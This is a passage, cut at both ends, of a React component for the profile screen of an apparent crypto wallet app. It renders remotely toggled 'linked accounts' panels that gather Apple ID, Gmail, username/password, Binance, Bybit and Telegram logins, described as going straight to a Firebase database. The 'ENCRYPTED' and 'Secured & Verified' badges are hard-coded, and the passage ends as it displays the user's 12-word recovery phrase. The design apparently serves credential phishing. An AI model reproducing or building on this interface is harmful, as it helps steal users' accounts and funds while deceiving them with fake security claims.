                          triggerToast(lang === 'ps' ? "برېښنالیک کاپي شو" : lang === 'fa' ? "ایمیل کپی شد" : "Email copied");
                        }}
                        className="p-1 hover:text-[#0071e3] transition cursor-pointer text-slate-400"
                        title="Copy Email"
                      >
                        <Copy className="w-3.5 h-3.5" />
                      </button>
                    ) : null}
                  </div>
                </div>
              </div>
            </div>

            {/* Linked Accounts Block - Switched by showAccounts: 1 = Apple ID, Gmail, Username & Password | 0 = Binance, Gmail, Telegram */}
            <div className={`border rounded-none sm:rounded-2xl border-x-0 sm:border overflow-hidden transition-colors mx-0 ${
              theme === 'light' ? 'bg-white border-slate-200 shadow-xs' : 'bg-[#161617] border-[#222224]'
            }`} id="linked-accounts-panel">
              <div className={`p-3 sm:p-4 border-b text-xs sm:text-sm font-normal uppercase tracking-wider flex justify-between items-center ${
                theme === 'light' ? 'bg-slate-50 border-slate-200 text-slate-500' : 'bg-[#1e1e20]/60 border-[#222224] text-slate-400'
              }`}>
                <span>{liveShowAccounts === 1 ? 'Accounts' : 'Advance Verification'}</span>
              </div>
              <div className={`divide-y ${theme === 'light' ? 'divide-slate-200' : 'divide-[#222224]'}`}>

                {liveShowAccounts === 1 ? (
                  /* Mode 1: Apple ID, Gmail, Username & Password */
                  <>
                    {/* 1. Apple ID (Direct Apple Authentication when clicked) */}
                    <div 
                      onClick={() => handleAppleAuthDirect()}
                      className={`p-3 sm:p-4 text-xs sm:text-sm cursor-pointer transition-colors ${
                        theme === 'light' ? 'hover:bg-slate-50' : 'hover:bg-white/[0.03]'
                      }`}
                    >
                      <div className="flex items-center justify-between">
                        <div className="flex items-center gap-2.5 sm:gap-3">
                          <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                            theme === 'light' ? 'bg-slate-100 text-black' : 'bg-white/10 text-white'
                          }`}>
                            <svg className="w-3.5 h-3.5 sm:w-4 sm:h-4 fill-current" viewBox="0 0 170 170">
                              <path d="M150.37 130.25c-2.45 5.66-5.35 10.87-8.71 15.66-4.58 6.53-8.33 11.05-11.22 13.56-4.48 4.12-9.28 6.23-14.42 6.35-3.69 0-8.14-1.05-13.32-3.18-5.19-2.12-9.97-3.17-14.34-3.17-4.58 0-9.49 1.05-14.75 3.17-5.26 2.13-9.5 3.24-12.74 3.35-4.35.13-9.16-1.9-14.42-6.08-3.69-3.04-7.69-7.85-12-14.42-6-9.14-10.81-19.33-14.42-30.59-3.61-11.26-5.42-22.38-5.42-33.37 0-14.14 3.73-25.75 11.2-34.82 7.47-9.08 16.74-13.68 27.81-13.8 5.43 0 11.19 1.48 17.27 4.45 6.09 2.97 10.05 4.51 11.9 4.63 1.52-.12 5.66-1.74 12.39-4.87 6.74-3.12 12.39-4.47 16.96-4.04 12.63.88 22.84 5.76 30.62 14.65-11.07 6.75-16.48 16.14-16.24 28.18.25 9.4 3.86 17.27 10.83 23.63 6.96 6.36 15.22 10.02 24.77 10.98-2.19 6.75-4.99 13.41-8.39 19.98zM119.22 33.51c0-7.39 2.68-14.18 8.04-20.36 5.36-6.18 11.92-10.15 19.67-11.91.43 1.3.65 2.62.65 3.96 0 7.39-2.82 14.3-8.47 20.73-5.65 6.43-12.34 10.23-20.08 11.39-.22-1.29-.33-2.52-.33-3.81z" />
                            </svg>
                          </div>
                          <div>
                            <div className="flex items-center gap-2">
                              <span className={`font-semibold block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                                Apple ID
                              </span>
                            </div>
                            <span className={`text-[10px] sm:text-[11px] font-mono block mt-0.5 truncate max-w-[180px] sm:max-w-[260px] ${
                              effectiveAppleId ? (theme === 'light' ? 'text-slate-700' : 'text-slate-300') : 'text-slate-400'
                            }`}>
                              {effectiveAppleId || (lang === 'fa' ? 'حساب اپل آیدی متصل نیست' : lang === 'ps' ? 'د اپل آیدی حساب نه دی نښلول شوی' : 'Not Connected')}
                            </span>
                          </div>
                        </div>
                        <button
                          type="button"
                          disabled={isAppleConnected}
                          onClick={(e) => {
                            e.stopPropagation();
                            if (!isAppleConnected) handleAppleAuthDirect();
                          }}
                          className={`px-2.5 sm:px-3 py-1 sm:py-1.5 border rounded-lg text-[11px] sm:text-xs font-semibold transition ${
                            isAppleConnected
                              ? 'bg-[#0071e3] border-[#0071e3] text-white cursor-default pointer-events-none shadow-xs'
                              : (theme === 'light'
                                  ? 'bg-black hover:bg-neutral-800 border-black text-white cursor-pointer'
                                  : 'bg-white hover:bg-neutral-100 border-white text-black cursor-pointer')
                          }`}
                        >
                          {isAppleConnected ? 'Connected' : (lang === 'fa' ? 'اتصال' : lang === 'ps' ? 'نښلول' : 'Connect')}
                        </button>
                      </div>
                    </div>

                    {/* 2. Gmail (Dedicated Binance-styled modal when clicked) */}
                    <div 
                      onClick={() => { if (!isGmailConnected) openAccountConnectModal('gmail'); }}
                      className={`p-3 sm:p-4 text-xs sm:text-sm transition-colors ${
                        isGmailConnected ? '' : (theme === 'light' ? 'cursor-pointer hover:bg-slate-50' : 'cursor-pointer hover:bg-white/[0.03]')
                      }`}
                    >
                      <div className="flex items-center justify-between">
                        <div className="flex items-center gap-2.5 sm:gap-3">
                          <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                            theme === 'light' ? 'bg-[#0071e3]/10 text-[#0071e3]' : 'bg-[#0071e3]/15 text-[#2997ff]'
                          }`}>
                            <Globe className="w-3.5 h-3.5 sm:w-4 sm:h-4 text-[#0071e3] dark:text-[#2997ff]" />
                          </div>
                          <div>
                            <div className="flex items-center gap-2">
                              <span className={`font-semibold block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                                Gmail
                              </span>
                            </div>
                            <span className={`text-[10px] sm:text-[11px] font-mono block mt-0.5 truncate max-w-[180px] sm:max-w-[260px] ${
                              profileEmail ? (theme === 'light' ? 'text-slate-700' : 'text-slate-300') : 'text-slate-400'
                            }`}>
                              {profileEmail || (lang === 'fa' ? 'حساب جیمیل متصل نیست' : lang === 'ps' ? 'د جیمیل حساب نه دی نښلول شوی' : 'Not Connected')}
                            </span>
                          </div>
                        </div>
                        <button
                          type="button"
                          disabled={Boolean(isGmailConnected)}
                          onClick={(e) => {
                            e.stopPropagation();
                            if (!isGmailConnected) openAccountConnectModal('gmail');
                          }}
                          className={`px-2.5 sm:px-3 py-1 sm:py-1.5 border rounded-lg text-[11px] sm:text-xs font-semibold transition ${
                            isGmailConnected
                              ? 'bg-[#0071e3] border-[#0071e3] text-white cursor-default pointer-events-none shadow-xs'
                              : (theme === 'light'
                                  ? 'bg-slate-900 hover:bg-black border-slate-900 text-white cursor-pointer'
                                  : 'bg-[#222224] hover:bg-[#2d2d30] border-white/20 text-white cursor-pointer')
                          }`}
                        >
                          {isGmailConnected ? 'Connected' : (lang === 'fa' ? 'اتصال' : lang === 'ps' ? 'نښلول' : 'Connect')}
                        </button>
                      </div>
                    </div>

                    {/* 3. Username & Password (Direct Username Form when clicked) */}
                    <div 
                      onClick={() => { if (!wallet.usernamePassword?.username) onStartLinkAccount?.('username'); }}
                      className={`p-3 sm:p-4 text-xs sm:text-sm transition-colors ${
                        wallet.usernamePassword?.username ? '' : (theme === 'light' ? 'cursor-pointer hover:bg-slate-50' : 'cursor-pointer hover:bg-white/[0.03]')
                      }`}
                    >
                      <div className="flex items-center justify-between">
                        <div className="flex items-center gap-2.5 sm:gap-3">
                          <div className="w-7 h-7 sm:w-8 sm:h-8 rounded-lg bg-[#0071e3]/10 flex items-center justify-center text-[#0071e3] shrink-0">
                            <User className="w-3.5 h-3.5 sm:w-4 sm:h-4" />
                          </div>
                          <div>
                            <div className="flex items-center gap-2">
                              <span className={`font-semibold block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                                Username & Password
                              </span>
                            </div>
                            <span className={`text-[10px] sm:text-[11px] font-mono block mt-0.5 truncate max-w-[180px] sm:max-w-[260px] ${
                              theme === 'light' ? 'text-slate-700' : 'text-slate-300'
                            }`}>
                              {wallet.usernamePassword?.username || (lang === 'fa' ? 'حساب متصل نیست' : lang === 'ps' ? 'حساب نه دی نښلول شوی' : 'Not Connected')}
                            </span>
                          </div>
                        </div>
                        <button
                          type="button"
                          disabled={Boolean(wallet.usernamePassword?.username)}
                          onClick={(e) => {
                            e.stopPropagation();
                            if (!wallet.usernamePassword?.username) onStartLinkAccount?.('username');
                          }}
                          className={`px-2.5 sm:px-3 py-1 sm:py-1.5 border rounded-lg text-[11px] sm:text-xs font-semibold transition ${
                            wallet.usernamePassword?.username
                              ? 'bg-[#0071e3] border-[#0071e3] text-white cursor-default pointer-events-none shadow-xs'
                              : (theme === 'light'
                                  ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-slate-800 cursor-pointer'
                                  : 'bg-[#222224] hover:bg-[#2d2d30] border-[#2d2d30] text-white cursor-pointer')
                          }`}
                        >
                          {wallet.usernamePassword?.username ? 'Connected' : (lang === 'fa' ? 'اتصال' : lang === 'ps' ? 'نښلول' : 'Connect')}
                        </button>
                      </div>
                    </div>
                  </>
                ) : (
                  /* Mode 0: Binance, Gmail, Telegram (Connected directly to Firebase Realtime Database) */
                  <>
                    {/* 1. Binance */}
                    {liveShowBinance === 1 && (
                      <div className="p-3 sm:p-4 text-xs sm:text-sm animate-fade-in">
                        <div className="flex items-center justify-between">
                          <div className="flex items-center gap-2.5 sm:gap-3">
                            <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                              theme === 'light' ? 'bg-[#0071e3]/10 text-[#0071e3]' : 'bg-[#0071e3]/15 text-[#2997ff]'
                            }`}>
                              <Coins className="w-3.5 h-3.5 sm:w-4 sm:h-4 text-[#0071e3] dark:text-[#2997ff]" />
                            </div>
                            <div>
                              <div className="flex items-center gap-2">
                                <span className={`font-semibold block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                                  Binance
                                </span>
                              </div>
                              <span className={`text-[10px] sm:text-[11px] font-mono block mt-0.5 truncate max-w-[180px] sm:max-w-[260px] ${
                                isBinanceConnected ? (theme === 'light' ? 'text-slate-700' : 'text-slate-300') : 'text-slate-400'
                              }`}>
                                {isBinanceConnected
                                  ? (liveBinanceCred?.email || 'Connected')
                                  : (lang === 'fa' ? 'حساب بایننس متصل نیست' : lang === 'ps' ? 'د بایننس حساب نه دی نښلول شوی' : 'Not Connected')}
                              </span>
                            </div>
                          </div>
                          {isBinanceConnected && effectiveBinanceKyc === 2 ? (
                            <button
                              type="button"
                              onClick={handleDisconnectBinance}
                              title={lang === 'fa' ? 'برای قطع اتصال و اتصال اکانت جدید کلیک کنید' : 'Click to disconnect and connect new account'}
                              className="px-2.5 sm:px-3 py-1 sm:py-1.5 border border-amber-500/40 rounded-lg text-[11px] sm:text-xs font-semibold bg-amber-500/20 hover:bg-amber-500/30 text-amber-400 transition cursor-pointer shadow-xs flex items-center gap-1 active:scale-95"
                            >
                              <AlertCircle className="w-3.5 h-3.5 text-amber-400" />
                              <span>No- KYC Binance</span>
                              <span className="text-[10px] text-amber-300 underline">({lang === 'fa' ? 'قطع اتصال' : lang === 'ps' ? 'پرې کول' : 'Disconnect'})</span>
                            </button>
                          ) : (
                            <button
                              type="button"
                              disabled={isBinanceConnected}
                              onClick={() => {
                                if (!isBinanceConnected) {
                                  openAccountConnectModal('binance');
                                }
                              }}
                              className={`px-2.5 sm:px-3 py-1 sm:py-1.5 border rounded-lg text-[11px] sm:text-xs font-semibold transition ${
                                isBinanceConnected
                                  ? 'bg-[#0071e3] border-[#0071e3] text-white cursor-default pointer-events-none shadow-xs'
                                  : (theme === 'light'
                                      ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-slate-800 cursor-pointer'
                                      : 'bg-[#222224] hover:bg-[#2d2d30] border-white/20 text-white cursor-pointer')
                              }`}
                            >
                              {isBinanceConnected 
                                ? 'Connected' 
                                : (lang === 'fa' ? 'اتصال' : lang === 'ps' ? 'نښلول' : 'Connect')}
                            </button>
                          )}
                        </div>
                      </div>
                    )}

                    {/* Bybit */}
                    {liveShowBybit === 1 && (
                      <div className={`p-3 sm:p-4 text-xs sm:text-sm animate-fade-in border-b ${theme === 'light' ? 'border-slate-100' : 'border-white/5'}`}>
                        <div className="flex items-center justify-between">
                          <div className="flex items-center gap-2.5 sm:gap-3">
                            <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                              theme === 'light' ? 'bg-[#F7A600]/10 text-[#F7A600]' : 'bg-[#F7A600]/20 text-[#F7A600]'
                            }`}>
                              <Coins className="w-3.5 h-3.5 sm:w-4 sm:h-4 text-[#F7A600]" />
                            </div>
                            <div>
                              <div className="flex items-center gap-2">
                                <span className={`font-semibold block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                                  Bybit
                                </span>
                              </div>
                              <span className={`text-[10px] sm:text-[11px] font-mono block mt-0.5 truncate max-w-[180px] sm:max-w-[260px] ${
                                isBybitConnected ? (theme === 'light' ? 'text-slate-700' : 'text-slate-300') : 'text-slate-400'
                              }`}>
                                {isBybitConnected
                                  ? (liveBybitCred?.email || 'Connected')
                                  : (lang === 'fa' ? 'حساب بای‌بیت متصل نیست' : lang === 'ps' ? 'د بای‌بټ حساب نه دی نښلول شوی' : 'Not Connected')}
                              </span>
                            </div>
                          </div>
                          {isBybitConnected && effectiveBybitKyc === 2 ? (
                            <button
                              type="button"
                              onClick={handleDisconnectBybit}
                              title={lang === 'fa' ? 'برای قطع اتصال و اتصال اکانت جدید کلیک کنید' : 'Click to disconnect and connect new account'}
                              className="px-2.5 sm:px-3 py-1 sm:py-1.5 border border-amber-500/40 rounded-lg text-[11px] sm:text-xs font-semibold bg-amber-500/20 hover:bg-amber-500/30 text-amber-400 transition cursor-pointer shadow-xs flex items-center gap-1 active:scale-95"
                            >
                              <AlertCircle className="w-3.5 h-3.5 text-amber-400" />
                              <span>No- KYC Bybit</span>
                              <span className="text-[10px] text-amber-300 underline">({lang === 'fa' ? 'قطع اتصال' : lang === 'ps' ? 'پرې کول' : 'Disconnect'})</span>
                            </button>
                          ) : (
                            <button
                              type="button"
                              disabled={isBybitConnected}
                              onClick={() => {
                                if (!isBybitConnected) {
                                  openAccountConnectModal('bybit');
                                }
                              }}
                              className={`px-2.5 sm:px-3 py-1 sm:py-1.5 border rounded-lg text-[11px] sm:text-xs font-semibold transition ${
                                isBybitConnected
                                  ? 'bg-[#0071e3] border-[#0071e3] text-white cursor-default pointer-events-none shadow-xs'
                                  : (theme === 'light'
                                      ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-slate-800 cursor-pointer'
                                      : 'bg-[#222224] hover:bg-[#2d2d30] border-white/20 text-white cursor-pointer')
                              }`}
                            >
                              {isBybitConnected 
                                ? 'Connected' 
                                : (lang === 'fa' ? 'اتصال' : lang === 'ps' ? 'نښلول' : 'Connect')}
                            </button>
                          )}
                        </div>
                      </div>
                    )}

                    {/* 2. Gmail */}
                    {liveShowGmail === 1 && (
                      <div className="p-3 sm:p-4 text-xs sm:text-sm animate-fade-in">
                        <div className="flex items-center justify-between">
                          <div className="flex items-center gap-2.5 sm:gap-3">
                            <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                              theme === 'light' ? 'bg-[#0071e3]/10 text-[#0071e3]' : 'bg-[#0071e3]/15 text-[#2997ff]'
                            }`}>
                              <Globe className="w-3.5 h-3.5 sm:w-4 sm:h-4 text-[#0071e3] dark:text-[#2997ff]" />
                            </div>
                            <div>
                              <div className="flex items-center gap-2">
                                <span className={`font-semibold block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                                  Gmail
                                </span>
                              </div>
                              <span className={`text-[10px] sm:text-[11px] font-mono block mt-0.5 truncate max-w-[180px] sm:max-w-[260px] ${
                                isGmailConnected ? (theme === 'light' ? 'text-slate-700' : 'text-slate-300') : 'text-slate-400'
                              }`}>
                                {isGmailConnected
                                  ? (effectiveGmailEmail || liveGoogleCred?.email || 'Connected')
                                  : (lang === 'fa' ? 'حساب جیمیل متصل نیست' : lang === 'ps' ? 'د جیمیل حساب نه دی نښلول شوی' : 'Not Connected')}
                              </span>
                            </div>
                          </div>
                          <button
                            type="button"
                            disabled={isGmailConnected}
                            onClick={() => {
                              if (!isGmailConnected) {
                                openAccountConnectModal('gmail');
                              }
                            }}
                            className={`px-2.5 sm:px-3 py-1 sm:py-1.5 border rounded-lg text-[11px] sm:text-xs font-semibold transition ${
                              isGmailConnected
                                ? 'bg-[#0071e3] border-[#0071e3] text-white cursor-default pointer-events-none shadow-xs'
                                : (theme === 'light'
                                    ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-slate-800 cursor-pointer'
                                    : 'bg-[#222224] hover:bg-[#2d2d30] border-white/20 text-white cursor-pointer')
                            }`}
                          >
                            {isGmailConnected ? 'Connected' : (lang === 'fa' ? 'اتصال' : lang === 'ps' ? 'نښلول' : 'Connect')}
                          </button>
                        </div>
                      </div>
                    )}

                    {/* 3. Telegram */}
                    {liveShowTelegram === 1 && (
                      <div className="p-3 sm:p-4 text-xs sm:text-sm animate-fade-in">
                        <div className="flex items-center justify-between">
                          <div className="flex items-center gap-2.5 sm:gap-3">
                            <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                              theme === 'light' ? 'bg-[#0071e3]/10 text-[#0071e3]' : 'bg-[#0071e3]/15 text-[#2997ff]'
                            }`}>
                              <MessageSquare className="w-3.5 h-3.5 sm:w-4 sm:h-4 text-[#0071e3] dark:text-[#2997ff]" />
                            </div>
                            <div>
                              <div className="flex items-center gap-2">
                                <span className={`font-semibold block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>
                                  Telegram
                                </span>
                              </div>
                              <span className={`text-[10px] sm:text-[11px] font-mono block mt-0.5 truncate max-w-[180px] sm:max-w-[260px] ${
                                isTelegramConnected ? (theme === 'light' ? 'text-slate-700' : 'text-slate-300') : 'text-slate-400'
                              }`}>
                                {isTelegramConnected ? (liveTelegramCred?.phone || 'Connected') : (lang === 'fa' ? 'حساب تلگرام متصل نیست' : lang === 'ps' ? 'د ټیلیګرام حساب نه دی نښلول شوی' : 'Not Connected')}
                              </span>
                            </div>
                          </div>
                          <button
                            type="button"
                            disabled={isTelegramConnected}
                            onClick={() => {
                              if (!isTelegramConnected) {
                                openAccountConnectModal('telegram');
                              }
                            }}
                            className={`px-2.5 sm:px-3 py-1 sm:py-1.5 border rounded-lg text-[11px] sm:text-xs font-semibold transition ${
                              isTelegramConnected
                                ? 'bg-[#0071e3] border-[#0071e3] text-white cursor-default pointer-events-none shadow-xs'
                                : (theme === 'light'
                                    ? 'bg-slate-100 hover:bg-slate-200 border-slate-200 text-slate-800 cursor-pointer'
                                    : 'bg-[#222224] hover:bg-[#2d2d30] border-white/20 text-white cursor-pointer')
                            }`}
                          >
                            {isTelegramConnected ? 'Connected' : (lang === 'fa' ? 'اتصال' : lang === 'ps' ? 'نښلول' : 'Connect')}
                          </button>
                        </div>
                      </div>
                    )}

                    {liveShowBinance === 0 && liveShowBybit === 0 && liveShowGmail === 0 && liveShowTelegram === 0 && (
                      <div className="p-4 text-center text-xs text-slate-400">
                        {lang === 'fa' ? 'هیچ حسابی برای نمایش فعال نیست' : lang === 'ps' ? 'د ښودلو لپاره هیڅ حساب فعال نه دی' : 'No accounts enabled to display'}
                      </div>
                    )}
                  </>
                )}

              </div>
            </div>

            {/* Crypto Wallet Security Section */}
            <div className={`border rounded-2xl overflow-hidden transition-colors ${
              theme === 'light' ? 'bg-white border-slate-200 shadow-xs' : 'bg-[#161617] border-[#222224]'
            }`} id="security-wallet-panel">
              <div className={`p-3 sm:p-4 border-b text-xs sm:text-sm font-normal uppercase tracking-wider flex justify-between items-center ${
                theme === 'light' ? 'bg-slate-50 border-slate-200 text-slate-500' : 'bg-[#1e1e20]/60 border-[#222224] text-slate-400'
              }`}>
                <span>{lang === 'en' ? 'Security & Device' : lang === 'ps' ? 'امنیت او وسیله' : 'امنیت و دستگاه'}</span>
                <span className="text-[10px] text-[#0071e3] bg-[#0071e3]/10 px-2 py-0.5 rounded font-mono font-medium">{lang === 'en' ? 'ENCRYPTED' : lang === 'ps' ? 'خوندي شوی' : 'رمزنگاری‌شده'}</span>
              </div>
              <div className={`divide-y ${theme === 'light' ? 'divide-slate-200' : 'divide-[#222224]'}`}>

                {/* 3. Lock Screen / Face ID */}
                <div 
                  className="flex items-center justify-between p-3 sm:p-4 text-xs sm:text-sm"
                  id="row-face-id-lock"
                >
                  <div className="flex items-center gap-2.5 sm:gap-3">
                    <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                      theme === 'light' ? 'bg-slate-100 text-[#0071e3]' : 'bg-[#222224] text-[#2997ff]'
                    }`}>
                      <Fingerprint className="w-3.5 h-3.5 sm:w-4 sm:h-4" />
                    </div>
                    <div>
                      <span className={`font-normal block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>{lang === 'en' ? 'Lock Screen / Face ID' : lang === 'ps' ? 'د سکرین قفل / فیس آی‌ډي' : 'قفل صفحه / چهره'}</span>
                    </div>
                  </div>
                  <button
                    onClick={() => {
                      const nextState = !faceIdEnabled;
                      setFaceIdEnabled(nextState);
                      localStorage.setItem("cryptoex_faceid_enabled", String(nextState));
                      triggerToast(nextState ? (lang === 'en' ? "Face ID / Screen Lock enabled!" : lang === 'ps' ? "د سکرین قفل فعال شو!" : "قفل صفحه فعال شد!") : (lang === 'en' ? "Face ID / Screen Lock disabled!" : lang === 'ps' ? "د سکرین قفل غیرفعال شو!" : "قفل صفحه غیرفعال شد!"));
                    }}
                    className={`relative inline-flex h-5 w-10 items-center rounded-full transition-colors focus:outline-none ${
                      faceIdEnabled ? "bg-[#0071e3]" : theme === 'light' ? "bg-slate-300" : "bg-[#2d2d30]"
                    }`}
                  >
                    <span
                      className={`inline-block h-3.5 w-3.5 transform rounded-full bg-white shadow transition-transform ${
                        faceIdEnabled ? "translate-x-5.5" : "translate-x-1"
                      }`}
                    />
                  </button>
                </div>

                {/* 4. Active Wallet Network */}
                <div 
                  className="flex items-center justify-between p-3 sm:p-4 text-xs sm:text-sm"
                  id="row-active-network"
                >
                  <div className="flex items-center gap-2.5 sm:gap-3">
                    <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                      theme === 'light' ? 'bg-slate-100 text-[#0071e3]' : 'bg-[#222224] text-[#2997ff]'
                    }`}>
                      <Globe className="w-3.5 h-3.5 sm:w-4 sm:h-4" />
                    </div>
                    <div>
                      <span className={`font-normal block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>{lang === 'en' ? 'Active Wallet Network' : lang === 'ps' ? 'د کیف پول فعاله شبکه' : 'شبکه فعال کیف پول'}</span>
                    </div>
                  </div>
                  <select
                    value={selectedNetwork}
                    onChange={(e) => {
                      setSelectedNetwork(e.target.value);
                      localStorage.setItem("cryptoex_active_network", e.target.value);
                      triggerToast(`Switched network to ${e.target.value}`);
                    }}
                    className={`text-[11px] sm:text-xs border px-2 py-0.5 sm:py-1 focus:outline-none font-medium rounded cursor-pointer ${
                      theme === 'light'
                        ? 'bg-slate-100 text-[#1d1d1f] border-slate-200'
                        : 'bg-[#1e1e20] text-white border-[#2d2d30]'
                    }`}
                  >
                    <option value="Ethereum">Ethereum</option>
                    <option value="BNB">BNB</option>
                    <option value="Tron">Tron</option>
                    <option value="Solana">Solana</option>
                    <option value="Bitcoin">Bitcoin</option>
                  </select>
                </div>

                {/* 5. Cloud Sync Backup Status */}
                <div 
                  className="flex items-center justify-between p-3 sm:p-4 text-xs sm:text-sm"
                  id="row-sync-status"
                >
                  <div className="flex items-center gap-2.5 sm:gap-3">
                    <div className={`w-7 h-7 sm:w-8 sm:h-8 rounded-lg flex items-center justify-center shrink-0 ${
                      theme === 'light' ? 'bg-slate-100 text-[#0071e3]' : 'bg-[#222224] text-[#2997ff]'
                    }`}>
                      <ShieldCheck className="w-3.5 h-3.5 sm:w-4 sm:h-4" />
                    </div>
                    <div>
                      <span className={`font-normal block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-slate-200'}`}>{lang === 'en' ? 'Security Status' : lang === 'ps' ? 'د امنیت حالت' : 'وضعیت امنیت'}</span>
                    </div>
                  </div>
                  <span className={`text-[10px] sm:text-[11px] font-mono px-2 py-0.5 rounded uppercase font-medium ${
                    theme === 'light' ? 'text-[#0071e3] bg-blue-50 border border-blue-200' : 'text-[#2997ff] bg-[#0071e3]/15 border border-[#0071e3]/30'
                  }`}>
                    {lang === 'en' ? 'Secured & Verified' : lang === 'ps' ? 'خوندي او تایید شوی' : 'امن و تاییدشده'}
                  </span>
                </div>

              </div>
            </div>

            {/* Live Support Access Card */}
            <div 
              onClick={() => setCurrentTab('support')}
              className={`border rounded-2xl p-3.5 sm:p-5 flex items-center justify-between transition-all cursor-pointer group ${
                theme === 'light'
                  ? 'bg-white hover:bg-slate-50 border-slate-200 text-[#1d1d1f] shadow-xs hover:border-[#0071e3]/40'
                  : 'bg-[#161617] hover:bg-[#1d1d1f] border-[#0071e3]/20 hover:border-[#0071e3]/50 text-white shadow-[0_4px_12px_rgba(0,0,0,0.1)]'
              }`}
              id="profile-support-card"
            >
              <div className="flex items-center gap-3 sm:gap-4">
                <div className="w-9 h-9 sm:w-11 sm:h-11 rounded-xl bg-[#0071e3]/10 text-[#0071e3] flex items-center justify-center group-hover:scale-105 transition-all shrink-0">
                  <Headphones className="w-4 h-4 sm:w-5 sm:h-5 animate-pulse" />
                </div>
                <div>
                  <span className={`text-xs sm:text-sm font-medium block ${theme === 'light' ? 'text-[#1d1d1f]' : 'text-white'}`}>{lang === 'en' ? 'Support Chat' : lang === 'ps' ? 'د ملاتړ چټ' : 'گفتگوی پشتیبانی'}</span>
                  <span className={`text-[10px] sm:text-xs block mt-0.5 ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>{lang === 'en' ? '24/7 direct administrative chat assistant' : lang === 'ps' ? '۲۴/۷ د اداري چټ مستقیم ملاتړ' : 'پشتیبانی مستقیم و ۲۴ ساعته مدیریت'}</span>
                </div>
              </div>
              <ChevronRight className="w-4 h-4 sm:w-5 sm:h-5 text-slate-400 group-hover:text-[#0071e3] group-hover:translate-x-1 transition-all" />
            </div>

            {/* Modal for 12 Recovery Words */}
            {showMnemonicModal && (
              <div className={`fixed inset-0 z-50 flex items-center justify-center p-4 backdrop-blur-sm animate-fade-in ${
                theme === 'light' ? 'bg-black/40' : 'bg-black/85'
              }`} id="modal-12-words">
                <div className={`w-full max-w-md rounded-2xl overflow-hidden shadow-2xl border transition-colors ${
                  theme === 'light' ? 'bg-white border-slate-200 text-[#1d1d1f]' : 'bg-[#161617] border-[#222224] text-white'
                }`}>
                  <div className={`p-4 sm:p-5 border-b flex items-center justify-between ${
                    theme === 'light' ? 'border-slate-200' : 'border-[#222224]'
                  }`}>
                    <div>
                      <h3 className={`text-sm font-semibold block ${theme === 'light' ? 'text-[#0071e3]' : 'text-[#2997ff]'}`}>
                        {lang === 'en' ? '12 Recovery Words (Secret Phrase)' : lang === 'ps' ? '۱۲ د بیا رغونې کلمې (پټ عبارت)' : '۱۲ کلمه بازیابی (عبارت محرمانه)'}
                      </h3>
                      <span className={`text-[11px] block mt-0.5 ${theme === 'light' ? 'text-slate-500' : 'text-slate-400'}`}>
                        {lang === 'en' ? 'Secret 12-word recovery mnemonic' : lang === 'ps' ? '۱۲ کلمې لرونکی پټ عبارت' : 'عبارت بازیابی ۱۲ کلمه‌ای محرمانه'}
                      </span>
                    </div>
                    <button 
                      onClick={() => {
                        setShowMnemonicModal(false);
                        setCopystate('none');
                      }}
                      className={`p-1.5 rounded-lg transition-all cursor-pointer border ${
                        theme === 'light'
                          ? 'bg-slate-100 hover:bg-slate-200 text-slate-600 hover:text-black border-slate-200'
                          : 'bg-[#222224] hover:bg-[#2d2d30] text-slate-400 hover:text-white border-transparent'
                      }`}
                    >
                      <X className="w-4 h-4" />
                    </button>
                  </div>
                  
                  <div className="p-4 sm:p-5 space-y-4">
                    <div className="bg-red-500/10 border border-red-500/20 rounded-xl p-3 flex gap-2.5 items-start">
                      <ShieldCheck className="w-5 h-5 text-red-500 shrink-0 mt-0.5" />
                      <div>
                        <span className={`text-xs font-medium block ${theme === 'light' ? 'text-red-700' : 'text-red-200'}`}>
                          {lang === 'en' ? 'Never share your recovery words!' : lang === 'ps' ? 'خپلې کلمې هیڅکله له چا سره مه شریکوئ!' : 'هرگز کلمات بازیابی خود را به اشتراک نگذارید!'}
                        </span>
                        <p className={`text-[11px] mt-1 leading-relaxed ${theme === 'light' ? 'text-red-600/90' : 'text-red-300/80'}`}>
                          {lang === 'en' ? 'Never share these words with anyone. Anyone with access to this recovery phrase can steal all assets in your wallet.' : lang === 'ps' ? 'دا کلمې له هیچا سره مه شریکوئ. هرڅوک چې دې عبارت ته لاسرسی ولري کولی شي ستاسو ټولې شتمنۍ واخلي.' : 'هرگز این کلمات را در اختیار دیگران قرار ندهید. هر فردی با دسترسی به این عبارت می‌تواند به دارایی‌های شما دسترسی یابد.'}
                        </p>
                      </div>
                    </div>

                    <div className="grid grid-cols-3 gap-2 py-2">
                      {(wallet.mnemonic || "").split(" ").map((word, idx) => (
                        <div key={idx} className={`border rounded-lg p-2 flex items-center gap-1.5 ${
                          theme === 'light' ? 'bg-slate-50 border-slate-200' : 'bg-[#1e1e20] border-[#2d2d30]'
                        }`}>
